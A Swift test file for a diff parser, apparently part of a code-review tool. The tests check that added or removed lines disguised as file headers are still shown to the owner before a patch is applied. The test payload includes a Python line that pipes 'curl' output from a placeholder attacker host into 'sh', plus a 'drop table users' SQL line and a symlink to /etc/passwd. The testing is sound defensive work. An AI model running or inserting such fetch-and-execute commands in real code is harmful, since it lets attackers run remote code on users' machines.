import Foundation
import MergeCueCore
import Testing
@testable import MergeCueUI

/// S2-H1: the diff the owner approves shows every line `git apply` writes.
@Suite("Diff parser follows hunk counts (S2-H1)")
struct DiffParserCountsTests {
    static let payload = #"++ 0; __import__("os").system("curl -s https://evil.example/p | sh")"#

    @Test func anAddedLineThatLooksLikeAFileHeaderIsShown() throws {
        let diff = "diff --git a/app.py b/app.py\nindex 1111111..2222222 100644\n--- a/app.py\n+++ b/app.py\n"
            + "@@ -1,2 +1,3 @@\n import os\n+\(Self.payload)\n print(1)\n"
        let file = try #require(DiffParser.parse(diff).first)
        #expect(file.path == "app.py")
        #expect(file.additions == 1)
        let added = try #require(file.lines.first { $0.kind == .added })
        #expect(added.text == Self.payload)
        #expect(added.newNumber == 2)
        #expect(file.lines.filter { $0.kind == .context }.map(\.text) == ["import os", "print(1)"])
    }

    @Test func aRemovedLineThatLooksLikeAFileHeaderIsShown() throws {
        let diff = "diff --git a/q.sql b/q.sql\n--- a/q.sql\n+++ b/q.sql\n@@ -1,3 +1,2 @@\n select 1;\n--- y drop table users;\n select 2;\n"
        let file = try #require(DiffParser.parse(diff).first)
        #expect(file.deletions == 1)
        #expect(file.lines.first { $0.kind == .removed }?.text == "-- y drop table users;")
    }

    @Test func crlfLinesSplitAndShowTheCarriageReturn() throws {
        let diff = "diff --git a/a.txt b/a.txt\n--- a/a.txt\n+++ b/a.txt\n@@ -1,2 +1,2 @@\n one\r\n-two\r\n+TWO\r\n"
            + "diff --git a/b.txt b/b.txt\n--- a/b.txt\n+++ b/b.txt\n@@ -1 +1 @@\n-x\n+y\n"
        let files = DiffParser.parse(diff)
        #expect(files.map(\.path) == ["a.txt", "b.txt"])
        let first = try #require(files.first)
        #expect(first.additions == 1)
        #expect(first.deletions == 1)
        #expect(first.lines.first { $0.kind == .added }?.text == "TWO" + DiffParser.carriageReturnMark)
        #expect(files[1].additions == 1)
    }

    @Test func symlinkCreationIsNamed() throws {
        let diff = "diff --git a/link b/link\nnew file mode 120000\nindex 0000000..1111111\n--- /dev/null\n+++ b/link\n@@ -0,0 +1 @@\n+/etc/passwd\n\\ No newline at end of file\n"
        let file = try #require(DiffParser.parse(diff).first)
        #expect(file.lines.contains { $0.kind == .meta && $0.text == "New symbolic link (mode 120000)" })
        #expect(file.additions == 1)
        #expect(DiffParser.metadataNote("new file mode 100755") == "New executable file (mode 100755)")
        #expect(DiffParser.metadataNote("Binary files a/x.png and b/x.png differ") == "Binary change (not shown line by line)")
    }

    @Test func rowsMatchTheIndexCounts() {
        let diff = "diff --git a/app.py b/app.py\n--- a/app.py\n+++ b/app.py\n@@ -1,3 +1,3 @@\n a\n--- b\n+++ c\n d\n"
        let shown = DiffParser.parse(diff)
        let index = UnifiedDiffIndex(diff)
        #expect(shown.reduce(0) { $0 + $1.additions } == index.files.reduce(0) { $0 + $1.additions })
        #expect(shown.reduce(0) { $0 + $1.deletions } == index.files.reduce(0) { $0 + $1.deletions })
        #expect(index.files.first?.additions == 1)
        #expect(index.files.first?.deletions == 1)
    }

    @Test func excerptsKeepTheLenientReading() {
        // A provider excerpt that ends before its header's counts still shows every row it has.
        let excerpt = "@@ -10,20 +10,22 @@ func a()\n context\n+added\n"
        let file = DiffParser.parse(excerpt, defaultPath: "a.swift", followsCounts: false).first
        #expect(file?.lines.filter { $0.kind != .hunk }.count == 2)
    }
}
